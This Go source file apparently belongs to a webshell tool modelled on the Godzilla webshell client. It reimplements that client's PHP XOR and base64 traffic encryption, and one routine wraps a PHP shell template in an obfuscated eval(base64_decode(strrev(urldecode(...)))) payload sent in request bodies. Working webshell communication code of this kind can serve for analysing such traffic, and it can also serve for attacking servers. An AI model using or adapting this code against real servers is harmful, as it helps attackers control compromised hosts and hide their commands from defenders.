package codec

import (
	"encoding/base64"
	"net/url"
	"strings"

	"xuantong/webshelllistener/engines/godzilla/assets"
)

// xform 是 PHP 系加解密共用的变换：base64( XOR )
type xform struct {
	pass string
	key  []byte
}

func newPHP(pass, secretKey string) xform {
	return xform{pass: pass, key: []byte(key16(secretKey))}
}

func (x *xform) enc(data []byte) string {
	return base64.StdEncoding.EncodeToString(xorShift(data, x.key))
}

func (x *xform) dec(b64 string) ([]byte, error) {
	raw, err := decodeBase64Tolerant(b64)
	if err != nil {
		return nil, err
	}
	return xorShift(raw, x.key), nil
}

// ---------------------------------------------------------------- PHP_XOR_BASE64

// PHPXorBase64 对应 shells/cryptions/phpXor/PhpXor.java
//
//	body   = pass=urlencode(base64(xor(plain)))
//	marker = md5(pass + key16) 前/后 16 位（小写）
type PHPXorBase64 struct{ xform }

func (c PHPXorBase64) Name() string { return "PHP_XOR_BASE64" }
func (c PHPXorBase64) Wraps() bool  { return true }
func (c PHPXorBase64) ContentType() string {
	return "application/x-www-form-urlencoded"
}

func (c PHPXorBase64) Encode(plain []byte) ([]byte, error) {
	return []byte(c.pass + "=" + url.QueryEscape(c.enc(plain))), nil
}

func (c PHPXorBase64) Decode(resp []byte) ([]byte, error) {
	l, r := bounds(c.pass, string(c.key), false)
	mid, err := middle(resp, l, r)
	if err != nil {
		return nil, err
	}
	return c.dec(string(mid))
}

// ---------------------------------------------------------------- PHP_XOR_RAW

// PHPXorRaw 对应 PhpXorRaw.java：body 直接是裸 XOR 字节，不 base64、无标记。
type PHPXorRaw struct{ xform }

func (c PHPXorRaw) Name() string { return "PHP_XOR_RAW" }
func (c PHPXorRaw) Wraps() bool  { return true }

func (c PHPXorRaw) Encode(plain []byte) ([]byte, error) {
	return xorShift(plain, c.key), nil
}

func (c PHPXorRaw) Decode(resp []byte) ([]byte, error) {
	return xorShift(trimSpace(resp), c.key), nil
}

// --------------------------------------------------- PHP_EVAL_XOR_BASE64

// PHPEvalXor 对应 PhpEvalXor.java：请求里多带一段自解码 eval 代码，
// 标记用 md5(secretKey + key16) 而非 md5(pass + key16)。
type PHPEvalXor struct {
	xform
	secretKey string
	evalBody  string
}

func newPHPEvalXor(pass, secretKey string) PHPEvalXor {
	c := PHPEvalXor{xform: newPHP(pass, secretKey), secretKey: secretKey}
	c.evalBody = buildEvalContent(secretKey, string(c.key))
	return c
}

// buildEvalContent 复刻 PhpEvalXor.generateEvalContent()：
// 马源码去掉 <?php → base64 → 反转 → urldecode(strrev(...)) 两层 URL 编码。
func buildEvalContent(secretKey, key string) string {
	shell := string(assets.PHPShellTemplate())
	shell = strings.ReplaceAll(shell, "{pass}", secretKey)
	shell = strings.ReplaceAll(shell, "{secretKey}", key)
	shell = strings.ReplaceAll(shell, "<?php", "")

	b64 := base64.StdEncoding.EncodeToString([]byte(shell))
	b64 = reverse(b64)
	inner := "eval(base64_decode(strrev(urldecode('" + url.QueryEscape(b64) + "'))));"
	return url.QueryEscape(inner)
}

func reverse(s string) string {
	b := []byte(s)
	for i, j := 0, len(b)-1; i < j; i, j = i+1, j-1 {
		b[i], b[j] = b[j], b[i]
	}
	return string(b)
}

func (c PHPEvalXor) Name() string { return "PHP_EVAL_XOR_BASE64" }
func (c PHPEvalXor) Wraps() bool  { return true }
func (c PHPEvalXor) ContentType() string {
	return "application/x-www-form-urlencoded"
}

func (c PHPEvalXor) Encode(plain []byte) ([]byte, error) {
	body := c.pass + "=" + c.evalBody + "&" + c.secretKey + "=" + url.QueryEscape(c.enc(plain))
	return []byte(body), nil
}

func (c PHPEvalXor) Decode(resp []byte) ([]byte, error) {
	l, r := bounds(c.secretKey, string(c.key), false)
	mid, err := middle(resp, l, r)
	if err != nil {
		return nil, err
	}
	return c.dec(string(mid))
}

// ---------------------------------------------------------------- helpers

func decodeBase64Tolerant(s string) ([]byte, error) {
	s = strings.TrimSpace(s)
	s = strings.ReplaceAll(s, "\r", "")
	s = strings.ReplaceAll(s, "\n", "")
	s = strings.ReplaceAll(s, "\\/", "/")   // PHP 马输出的 json 转义
	s = strings.ReplaceAll(s, "\\\\", "\\") // 同上
	return base64.StdEncoding.DecodeString(s)
}

func trimSpace(b []byte) []byte {
	i, j := 0, len(b)
	for i < j && (b[i] == ' ' || b[i] == '\r' || b[i] == '\n' || b[i] == '\t') {
		i++
	}
	for j > i && (b[j-1] == ' ' || b[j-1] == '\r' || b[j-1] == '\n' || b[j-1] == '\t') {
		j--
	}
	return b[i:j]
}
